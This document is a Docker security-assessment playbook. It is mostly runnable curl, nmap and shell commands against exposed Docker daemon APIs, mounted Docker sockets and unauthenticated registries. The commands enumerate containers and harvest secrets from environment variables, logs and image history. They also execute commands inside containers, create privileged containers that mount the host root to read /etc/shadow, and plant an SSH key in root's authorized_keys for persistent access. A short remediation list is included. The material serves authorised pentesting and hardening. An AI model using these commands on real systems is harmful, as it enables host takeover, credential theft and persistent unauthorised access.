# Docker & Container Security Assessment — Daemon Exposure, Escape, Registry Enumeration

Comprehensive security testing methodology for Docker environments covering exposed daemon APIs, container enumeration, privilege escalation, socket mount escapes, and private registry abuse.

## Overview

Docker containers are widely deployed in production environments, but misconfigurations in the Docker daemon, container runtime settings, and registry access controls can lead to full host compromise. An exposed Docker daemon API (TCP 2375/2376) grants unauthenticated root-level access to the host. Privileged containers and mounted Docker sockets provide container escape paths. This playbook systematically tests each attack vector from external detection to full exploitation.

## Prerequisites

- Kali Linux or equivalent pentest distribution
- Tools: `nmap`, `curl`, `docker` CLI, `nuclei`, `masscan`, `jq`
- Python 3 with `requests` library
- Network access to target Docker hosts and registries
- Output directory prepared:

```bash
TARGET="target.com"
mkdir -p /workspace/output/TARGET_docker_security
OUTDIR="/workspace/output/TARGET_docker_security"
```

---

## Phase 1: Detect Docker Daemon Exposure (2375/2376)

```bash
# Scan for exposed Docker daemon ports
nmap -sV -p 2375,2376,2377,4243,4244 "$TARGET" -oN "$OUTDIR/nmap_docker.txt"

# Broader scan for Docker daemon across a subnet
masscan -p2375,2376 "$TARGET/24" --rate=1000 -oG "$OUTDIR/masscan_docker.txt" 2>/dev/null

# Test unauthenticated API access on port 2375 (unencrypted)
curl -s "http://$TARGET:2375/version" | jq . > "$OUTDIR/docker_version.json"
curl -s "http://$TARGET:2375/info" | jq . > "$OUTDIR/docker_info.json"

# Test TLS-protected API on port 2376 (often misconfigured with no client cert)
curl -s -k "https://$TARGET:2376/version" | jq . >> "$OUTDIR/docker_version.json"

# Check for Docker API on non-standard ports
for port in 2375 2376 4243 4244 9375 2377; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" "http://$TARGET:$port/version" --connect-timeout 3)
  [ "$RESP" = "200" ] && echo "[EXPOSED] Docker API on port $port" | tee -a "$OUTDIR/findings.txt"
done

# Nuclei Docker daemon check
nuclei -u "http://$TARGET:2375" -tags docker -o "$OUTDIR/nuclei_docker.txt"

# Check Docker Swarm manager exposure
curl -s "http://$TARGET:2377/v1.24/swarm" | jq . > "$OUTDIR/swarm_info.json" 2>/dev/null
```

---

## Phase 2: Enumerate Images and Containers via API

```bash
# List all containers (running and stopped)
curl -s "http://$TARGET:2375/containers/json?all=true" | jq . > "$OUTDIR/containers.json"

# Extract container names, images, and states
curl -s "http://$TARGET:2375/containers/json?all=true" | \
  jq -r '.[] | "\(.Id[:12]) \(.Names[0]) \(.Image) \(.State) \(.Status)"' \
  | tee "$OUTDIR/container_list.txt"

# List all images on the host
curl -s "http://$TARGET:2375/images/json" | jq . > "$OUTDIR/images.json"
curl -s "http://$TARGET:2375/images/json" | \
  jq -r '.[] | "\(.Id[:12]) \(.RepoTags // ["<none>"])"' | tee "$OUTDIR/image_list.txt"

# Inspect each running container for sensitive config
for CID in $(curl -s "http://$TARGET:2375/containers/json" | jq -r '.[].Id'); do
  echo "=== Container: $CID ===" >> "$OUTDIR/container_inspect.txt"
  curl -s "http://$TARGET:2375/containers/$CID/json" | \
    jq '{Name, Image, Env: .Config.Env, Mounts, HostConfig: {Privileged: .HostConfig.Privileged, Binds: .HostConfig.Binds, NetworkMode: .HostConfig.NetworkMode, PidMode: .HostConfig.PidMode}}' \
    >> "$OUTDIR/container_inspect.txt"
done

# Read environment variables (often contain secrets)
curl -s "http://$TARGET:2375/containers/json" | jq -r '.[].Id' | while read CID; do
  echo "--- $CID ---" >> "$OUTDIR/container_envs.txt"
  curl -s "http://$TARGET:2375/containers/$CID/json" | \
    jq -r '.Config.Env[]' >> "$OUTDIR/container_envs.txt" 2>/dev/null
done

# Read container logs for credential leaks
for CID in $(curl -s "http://$TARGET:2375/containers/json" | jq -r '.[].Id[:12]'); do
  curl -s "http://$TARGET:2375/containers/$CID/logs?stdout=true&stderr=true&tail=200" \
    > "$OUTDIR/logs_${CID}.txt" 2>/dev/null
done
```

---

## Phase 3: Check for Privileged Containers

```bash
# Identify containers running with --privileged flag
curl -s "http://$TARGET:2375/containers/json?all=true" | jq -r '.[].Id' | while read CID; do
  PRIV=$(curl -s "http://$TARGET:2375/containers/$CID/json" | jq '.HostConfig.Privileged')
  CAPS=$(curl -s "http://$TARGET:2375/containers/$CID/json" | jq '.HostConfig.CapAdd')
  PID_MODE=$(curl -s "http://$TARGET:2375/containers/$CID/json" | jq -r '.HostConfig.PidMode')
  NET_MODE=$(curl -s "http://$TARGET:2375/containers/$CID/json" | jq -r '.HostConfig.NetworkMode')

  if [ "$PRIV" = "true" ]; then
    echo "[CRITICAL] Privileged container: $CID" | tee -a "$OUTDIR/privileged.txt"
  fi
  if echo "$CAPS" | grep -q "SYS_ADMIN\|SYS_PTRACE\|NET_ADMIN"; then
    echo "[HIGH] Dangerous capabilities on $CID: $CAPS" | tee -a "$OUTDIR/privileged.txt"
  fi
  if [ "$PID_MODE" = "host" ]; then
    echo "[HIGH] Host PID namespace on $CID" | tee -a "$OUTDIR/privileged.txt"
  fi
  if [ "$NET_MODE" = "host" ]; then
    echo "[HIGH] Host network mode on $CID" | tee -a "$OUTDIR/privileged.txt"
  fi
done

# Execute command in a running container (RCE via API)
CID=$(curl -s "http://$TARGET:2375/containers/json" | jq -r '.[0].Id')
EXEC_ID=$(curl -s -X POST "http://$TARGET:2375/containers/$CID/exec" \
  -H "Content-Type: application/json" \
  -d '{"AttachStdout":true,"Cmd":["id"]}' | jq -r '.Id')
curl -s -X POST "http://$TARGET:2375/exec/$EXEC_ID/start" \
  -H "Content-Type: application/json" \
  -d '{"Detach":false}' | tee "$OUTDIR/exec_id.txt"

# Create a new container mounting the host filesystem
curl -s -X POST "http://$TARGET:2375/containers/create?name=pwned" \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["cat", "/host/etc/shadow"],
    "HostConfig": {
      "Binds": ["/:/host:ro"]
    }
  }' | tee "$OUTDIR/create_mount.json"
```

---

## Phase 4: Docker Socket Mount Escape

When inside a container that has `/var/run/docker.sock` mounted, you can control the host Docker daemon.

```bash
# Detect if inside a Docker container
cat /proc/1/cgroup 2>/dev/null | grep -i docker && echo "Running inside Docker"
ls -la /var/run/docker.sock 2>/dev/null && echo "Docker socket is mounted!"

# Use the mounted socket to list host containers
curl -s --unix-socket /var/run/docker.sock "http://localhost/containers/json" | jq .

# Escape: create a privileged container with host filesystem access
curl -s --unix-socket /var/run/docker.sock -X POST \
  "http://localhost/containers/create?name=escape" \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["/bin/sh", "-c", "cat /host/etc/shadow"],
    "HostConfig": {
      "Binds": ["/:/host"],
      "Privileged": true
    }
  }'

# Start the escape container
curl -s --unix-socket /var/run/docker.sock -X POST \
  "http://localhost/containers/escape/start"

# Read the output (host /etc/shadow)
curl -s --unix-socket /var/run/docker.sock \
  "http://localhost/containers/escape/logs?stdout=true" | tee "$OUTDIR/socket_escape.txt"

# Alternative: write SSH key to host for persistent access
curl -s --unix-socket /var/run/docker.sock -X POST \
  "http://localhost/containers/create?name=ssh_escape" \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["/bin/sh", "-c", "mkdir -p /host/root/.ssh && echo ssh-rsa AAAA...your_key >> /host/root/.ssh/authorized_keys"],
    "HostConfig": {"Binds": ["/:/host"], "Privileged": true}
  }'

# Cleanup: stop and remove escape containers
curl -s --unix-socket /var/run/docker.sock -X POST "http://localhost/containers/escape/stop"
curl -s --unix-socket /var/run/docker.sock -X DELETE "http://localhost/containers/escape"
```

---

## Phase 5: Private Registry Enumeration

```bash
# Detect Docker registries on common ports
nmap -sV -p 5000,5001,443 "$TARGET" -oN "$OUTDIR/nmap_registry.txt"

# Check for unauthenticated access to Docker registry v2 API
curl -s "http://$TARGET:5000/v2/" | tee "$OUTDIR/registry_v2.json"
curl -s "http://$TARGET:5000/v2/_catalog" | jq . > "$OUTDIR/registry_catalog.json"

# Enumerate all repositories
REPOS=$(curl -s "http://$TARGET:5000/v2/_catalog" | jq -r '.repositories[]')
echo "$REPOS" | tee "$OUTDIR/registry_repos.txt"

# List tags for each repository
for repo in $REPOS; do
  echo "=== $repo ===" >> "$OUTDIR/registry_tags.txt"
  curl -s "http://$TARGET:5000/v2/$repo/tags/list" | jq . >> "$OUTDIR/registry_tags.txt"
done

# Pull and inspect image manifests for secrets
for repo in $REPOS; do
  TAGS=$(curl -s "http://$TARGET:5000/v2/$repo/tags/list" | jq -r '.tags[]' 2>/dev/null)
  for tag in $TAGS; do
    curl -s "http://$TARGET:5000/v2/$repo/manifests/$tag" \
      -H "Accept: application/vnd.docker.distribution.manifest.v2+json" \
      > "$OUTDIR/manifest_${repo//\//_}_${tag}.json"
  done
done

# Extract image layer history for leaked secrets
for repo in $REPOS; do
  LATEST=$(curl -s "http://$TARGET:5000/v2/$repo/tags/list" | jq -r '.tags[0]')
  CONFIG_DIGEST=$(curl -s "http://$TARGET:5000/v2/$repo/manifests/$LATEST" \
    -H "Accept: application/vnd.docker.distribution.manifest.v2+json" | \
    jq -r '.config.digest')
  curl -s "http://$TARGET:5000/v2/$repo/blobs/$CONFIG_DIGEST" | \
    jq '.history' > "$OUTDIR/history_${repo//\//_}.json" 2>/dev/null
done

# Search for secrets in image configs
grep -riE 'password|secret|api_key|token|AWS_|PRIVATE' "$OUTDIR"/history_*.json \
  | tee "$OUTDIR/registry_secrets.txt"
```

---

## Report Template

```
## Docker/Container Security Assessment — $TARGET

### Executive Summary
[Summary of Docker daemon exposure level, container escape risks, and registry security posture]

### Findings

| # | Finding                              | Severity | Evidence File           |
|---|--------------------------------------|----------|-------------------------|
| 1 | Docker daemon exposed on TCP 2375    | Critical | docker_version.json     |
| 2 | Unauthenticated container management | Critical | containers.json         |
| 3 | Privileged containers running        | Critical | privileged.txt          |
| 4 | Docker socket mounted in container   | Critical | socket_escape.txt       |
| 5 | Private registry unauthenticated     | High     | registry_catalog.json   |
| 6 | Secrets in container env variables   | High     | container_envs.txt      |
| 7 | Secrets in image layer history       | High     | registry_secrets.txt    |

### Remediation
1. Never expose Docker daemon on TCP; use TLS with mutual client certificate authentication
2. Remove `--privileged` flag; use granular capabilities instead
3. Never mount `/var/run/docker.sock` into application containers
4. Enable authentication on private Docker registries
5. Use Docker secrets or a vault instead of environment variables for credentials
6. Implement Docker Content Trust for image signing
7. Use read-only filesystems (`--read-only`) and drop all capabilities by default
8. Deploy container runtime security (Falco, Sysdig) for anomaly detection
```

## Pro Tips

1. **Exposed Docker API = root on the host** — a single `curl` command can mount `/` and read `/etc/shadow`
2. **Environment variables** are the most common place developers store database passwords, API keys, and tokens
3. **Image layer history** persists even after `docker image rm` on the registry — deleted secrets are still in layers
4. **Docker socket** inside a container is equivalent to root on the host; check for it in every container pentest
5. **Swarm mode** on port 2377 exposes cluster-wide secrets and service configs
6. **Registry v2 API** often lacks auth on internal networks — enumerate all repos and check for production images with embedded credentials
